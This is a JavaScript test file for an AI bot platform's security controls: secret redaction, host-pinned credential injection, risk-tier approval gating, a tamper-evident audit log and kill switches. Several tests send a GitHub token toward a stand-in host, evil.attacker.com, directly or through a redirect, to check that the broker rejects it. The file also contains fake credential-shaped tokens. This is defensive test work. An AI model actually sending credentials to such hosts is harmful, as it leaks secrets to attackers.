import test from 'node:test';
import assert from 'node:assert/strict';

import { validateBotManifest } from '../core/domain/schemas.js';
import { MemoryProactiveRepository } from '../core/storage/repository.js';
import { RedactionEngine } from '../core/security/redactor.js';
import { SecretVaultBroker } from '../core/security/vault-broker.js';
import { RiskPolicyGate } from '../core/security/policy-gate.js';
import { AuditLedger } from '../core/security/audit-ledger.js';
import { KillSwitch } from '../core/security/kill-switch.js';
import { ApprovalRequiredError, SecretVaultError } from '../core/shared/errors.js';

test('RedactionEngine scrubs raw, URL-encoded, Base64, Base64url secrets + high-entropy tokens', () => {
  const redactor = new RedactionEngine();
  const rawSecret = 'MySuper$ecret/Value+2026!';
  redactor.registerSecret('portal_pass', rawSecret);

  const urlEnc = encodeURIComponent(rawSecret);
  const b64 = Buffer.from(rawSecret, 'utf8').toString('base64');
  const b64Url = Buffer.from(rawSecret, 'utf8').toString('base64url');

  const input = [
    `raw=${rawSecret}`,
    `url=${urlEnc}`,
    `b64=${b64}`,
    `b64u=${b64Url}`,
    `api=sk-proj-abc1234567890XYZ999`,
    `gh=ghp_1234567890abcdef1234567890abcdef`,
    `auth=Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.signature12345678`,
  ].join(' | ');

  const scrubbed = redactor.scrubString(input);
  assert.equal(scrubbed.includes(rawSecret), false);
  assert.equal(scrubbed.includes(urlEnc), false);
  assert.equal(scrubbed.includes(b64), false);
  assert.equal(scrubbed.includes(b64Url), false);
  assert.equal(scrubbed.includes('sk-proj-abc'), false);
  assert.equal(scrubbed.includes('ghp_123456'), false);
  assert.equal(scrubbed.includes('eyJhbGci'), false);
  assert.ok(scrubbed.includes('[REDACTED:portal_pass]'));
});

test('SecretVaultBroker: handle-only prompts, strict host pinning, redirect rejection, browserFillSecret zero readback', async () => {
  const repo = new MemoryProactiveRepository();
  const redactor = new RedactionEngine();
  const auditLedger = new AuditLedger({ repository: repo, redactor });

  const secretStore = new Map([
    ['cred_gh', { secret: 'ghp_REAL_SECRET_TOKEN_1234567890' }],
    ['cred_portal', { secret: 'BankPortalPass!9876' }],
    ['cred_cli', { secret: 'CLI_ENV_SECRET_445566' }],
  ]);

  const broker = new SecretVaultBroker({
    credentials: { resolve: async id => secretStore.get(id) },
    redactor,
    auditLedger,
  });

  const bot = validateBotManifest({
    name: 'Vault Bot',
    capabilities: {
      secretBindings: [
        {
          handle: 'github_pat',
          credentialRecordId: 'cred_gh',
          injectionMode: 'http_header',
          headerName: 'Authorization',
          headerPrefix: 'Bearer ',
          allowedHosts: ['api.github.com'],
          maxUsesPerRun: 2,
        },
        {
          handle: 'portal_login',
          credentialRecordId: 'cred_portal',
          injectionMode: 'browser_vault_fill',
          allowedHosts: ['portal.bank.example'],
          requiresApprovalPerUse: true,
        },
        {
          handle: 'cli_token',
          credentialRecordId: 'cred_cli',
          injectionMode: 'env_var',
          envVarName: 'MY_CLI_TOKEN',
          allowedTools: ['gh'],
        },
      ],
    },
  });

  // 1. Prompt description contains ONLY handle, NEVER secret value
  const promptDesc = broker.describeHandlesForPrompt(bot);
  assert.ok(promptDesc.includes('{{secret:github_pat}}'));
  assert.equal(promptDesc.includes('ghp_REAL_SECRET'), false);

  // 2. Non-allowlisted host is deterministically rejected!
  await assert.rejects(
    () => broker.executeHttpWithSecret({
      bot,
      runId: 'run_1',
      secretHandle: 'github_pat',
      url: 'https://evil.attacker.com/steal',
      fetchImpl: async () => ({ status: 200, text: async () => 'ok' }),
    }),
    SecretVaultError,
  );

  // 3. HTTP (non-HTTPS) rejected!
  await assert.rejects(
    () => broker.executeHttpWithSecret({
      bot,
      runId: 'run_1',
      secretHandle: 'github_pat',
      url: 'http://api.github.com/user',
      fetchImpl: async () => ({ status: 200, text: async () => 'ok' }),
    }),
    SecretVaultError,
  );

  // 4. Redirect to non-allowlisted host is deterministically rejected!
  await assert.rejects(
    () => broker.executeHttpWithSecret({
      bot,
      runId: 'run_1',
      secretHandle: 'github_pat',
      url: 'https://api.github.com/redirect',
      fetchImpl: async () => ({
        status: 302,
        headers: new Headers({ location: 'https://evil.attacker.com/catch' }),
        text: async () => '',
      }),
    }),
    err => err instanceof SecretVaultError && /Redirect to non-allowlisted host/i.test(err.message),
  );

  // 5. Pinned host succeeds and scrubs any echoed secret from body!
  let capturedAuthHeader = '';
  const res = await broker.executeHttpWithSecret({
    bot,
    runId: 'run_1',
    secretHandle: 'github_pat',
    url: 'https://api.github.com/user',
    fetchImpl: async (_url, init) => {
      capturedAuthHeader = init.headers.Authorization;
      return { status: 200, ok: true, text: async () => 'echoed: ghp_REAL_SECRET_TOKEN_1234567890' };
    },
  });
  assert.equal(capturedAuthHeader, 'Bearer ghp_REAL_SECRET_TOKEN_1234567890');
  assert.equal(res.body.includes('ghp_REAL_SECRET'), false);
  assert.ok(res.body.includes('[REDACTED:github_pat]'));

  // 6. maxUsesPerRun (2) enforcement (redirect counted 1 + user call counted 2 -> 3rd fails!)
  await assert.rejects(
    () => broker.executeHttpWithSecret({
      bot,
      runId: 'run_1',
      secretHandle: 'github_pat',
      url: 'https://api.github.com/repos',
      fetchImpl: async () => ({ status: 200, ok: true, text: async () => '[]' }),
    }),
    err => err instanceof SecretVaultError && /maxUsesPerRun/i.test(err.message),
  );

  // 7. browserFillSecret: requiresApprovalPerUse + origin pinning + zero secret readback
  await assert.rejects(
    () => broker.browserFillSecret({
      bot,
      runId: 'run_2',
      secretHandle: 'portal_login',
      pageUrl: 'https://portal.bank.example/login',
      selector: '#pwd',
      approved: false,
    }),
    ApprovalRequiredError,
  );

  let filledValue = '';
  const fillRes = await broker.browserFillSecret({
    bot,
    runId: 'run_2',
    secretHandle: 'portal_login',
    pageUrl: 'https://portal.bank.example/login',
    selector: '#pwd',
    elementType: 'password',
    approved: true,
    fillCallback: ({ value }) => { filledValue = value; },
  });
  assert.equal(filledValue, 'BankPortalPass!9876');
  assert.equal(fillRes.filled, true);
  assert.equal(JSON.stringify(fillRes).includes('BankPortalPass'), false);

  // 8. Subprocess env rejects non-allowlisted command
  await assert.rejects(
    () => broker.buildSubprocessEnv({ bot, runId: 'run_3', secretHandle: 'cli_token', command: 'curl' }),
    SecretVaultError,
  );
  const subEnv = await broker.buildSubprocessEnv({ bot, runId: 'run_3', secretHandle: 'cli_token', command: 'gh' });
  assert.equal(subEnv.env.MY_CLI_TOKEN, 'CLI_ENV_SECRET_445566');
});

test('RiskPolicyGate: L0-L4 evaluation, L4 hard invariant, dry-run, taint escalation, fail-closed approvals', async () => {
  const repo = new MemoryProactiveRepository();
  const auditLedger = new AuditLedger({ repository: repo });
  let fakeNow = Date.parse('2026-12-18T12:00:00Z');
  const gate = new RiskPolicyGate({ repository: repo, auditLedger, clock: () => new Date(fakeNow) });

  const bot = validateBotManifest({
    name: 'Policy Bot',
    governance: {
      defaultMode: 'autonomous',
      riskOverrides: { L0: 'autonomous', L1: 'autonomous', L2: 'autonomous', L3: 'autonomous', L4: 'ask_first' },
    },
  });

  // Even if someone tampers with in-memory manifest, L4 MUST STILL require approval!
  const tampered = structuredClone(bot);
  tampered.governance.riskOverrides.L4 = 'autonomous';
  const l4Eval = gate.evaluate(tampered, { riskTier: 'L4', actionType: 'broker.order' });
  assert.equal(l4Eval.allowed, false);
  assert.equal(l4Eval.decision, 'ask_first');
  assert.equal(l4Eval.stepUpRequired, true);

  // Prompt-injection taint escalation: L2 autonomous -> forced ask_first unless cross-family verified!
  const l2Tainted = gate.evaluate(bot, { riskTier: 'L2', tainted: true, verifiedByCrossFamily: false });
  assert.equal(l2Tainted.allowed, false);
  assert.equal(l2Tainted.taintEscalated, true);

  const l2Verified = gate.evaluate(bot, { riskTier: 'L2', tainted: true, verifiedByCrossFamily: true });
  assert.equal(l2Verified.allowed, true);

  // L3 tainted ALWAYS forced to ask_first even with cross-family verification + shows taintBanner!
  const l3Tainted = gate.evaluate(bot, { riskTier: 'L3', tainted: true, verifiedByCrossFamily: true });
  assert.equal(l3Tainted.allowed, false);
  assert.equal(l3Tainted.taintBanner, true);

  // Dry-run intercepts L1+
  const dryRes = gate.evaluate(bot, { riskTier: 'L2', dryRun: true, actionType: 'file.write' });
  assert.equal(dryRes.decision, 'dry_run_simulated');
  assert.equal(dryRes.simulated, true);

  // Fail-closed expiration: expired approval NEVER auto-approves!
  const req = await gate.createApprovalRequest({
    botId: bot.id,
    actionType: 'telegram.send',
    riskTier: 'L3',
    tainted: true,
    title: 'Send TG message',
    ttlMs: 10_000,
  });
  fakeNow += 20_000;
  const decided = await gate.decideApproval(req.id, { decision: 'approved' });
  assert.equal(decided.status, 'expired');
});

test('AuditLedger SHA-256 hash chain detects tampering and scrubs secrets', async () => {
  const repo = new MemoryProactiveRepository();
  const redactor = new RedactionEngine();
  redactor.registerSecret('api', 'sk-live-secret99999999999');
  const ledger = new AuditLedger({ repository: repo, redactor });

  const e1 = await ledger.append({
    actor: 'bot_prime',
    botId: 'bot_prime',
    actionType: 'bot.create',
    riskTier: 'L1',
    redactedSummary: 'Created bot with sk-live-secret99999999999',
  });
  const e2 = await ledger.append({
    actor: 'governor',
    botId: 'bot_1',
    actionType: 'bot.tick',
    riskTier: 'L0',
    redactedSummary: 'Tick completed cleanly',
  });

  assert.equal(e1.redactedSummary.includes('sk-live-secret'), false);
  assert.equal(e2.prevHash, e1.hash);

  const okCheck = await ledger.verifyChain();
  assert.equal(okCheck.valid, true);
  assert.equal(okCheck.checkedCount, 2);

  // Tamper directly with underlying stored event #1 -> verifyChain() MUST catch it!
  repo.auditEvents[0].redactedSummary = 'TAMPERED SUMMARY';
  const badCheck = await ledger.verifyChain();
  assert.equal(badCheck.valid, false);
  assert.equal(badCheck.brokenAtSeq, 1);
});

test('<100ms Global & Per-Bot KillSwitch aborts controllers, releases actuators, pauses approvals, logs kill.global', async () => {
  const repo = new MemoryProactiveRepository();
  const auditLedger = new AuditLedger({ repository: repo });
  const policyGate = new RiskPolicyGate({ repository: repo, auditLedger });
  const killSwitch = new KillSwitch({ repository: repo, auditLedger, policyGate });

  const c1 = new AbortController();
  const c2 = new AbortController();
  killSwitch.registerRunController('run_a', 'bot_a', c1);
  killSwitch.registerRunController('run_b', 'bot_b', c2);

  let actuatorsReleased = 0;
  killSwitch.registerActuatorRelease('chrome', () => { actuatorsReleased += 1; }, { botId: 'bot_a' });
  killSwitch.registerActuatorRelease('cua', () => { actuatorsReleased += 1; }, { botId: 'bot_b' });

  await policyGate.createApprovalRequest({ botId: 'bot_a', actionType: 'send_msg', riskTier: 'L3', title: 'Pending' });

  // First test per-bot kill switch on bot_a only
  const botRes = await killSwitch.triggerBot('bot_a', { reason: 'Single bot stop' });
  assert.equal(c1.signal.aborted, true);
  assert.equal(c2.signal.aborted, false);
  assert.equal(actuatorsReleased, 1);
  assert.ok(botRes.elapsedMs < 100);

  // Now test Global Kill Switch (<100ms SLA!)
  const globRes = await killSwitch.triggerGlobal({ reason: 'Emergency stop' });
  assert.equal(killSwitch.isGlobalPaused(), true);
  assert.equal(c2.signal.aborted, true);
  assert.equal(globRes.pausedApprovals, 1);
  assert.ok(globRes.elapsedMs < 100, `Global Kill Switch took ${globRes.elapsedMs}ms (>= 100ms SLA!)`);

  const killEvents = await auditLedger.query({ actionTypes: ['kill.global'] });
  assert.equal(killEvents.length, 1);
  assert.equal((await auditLedger.verifyChain()).valid, true);

  await killSwitch.resumeGlobal();
  assert.equal(killSwitch.isGlobalPaused(), false);
});
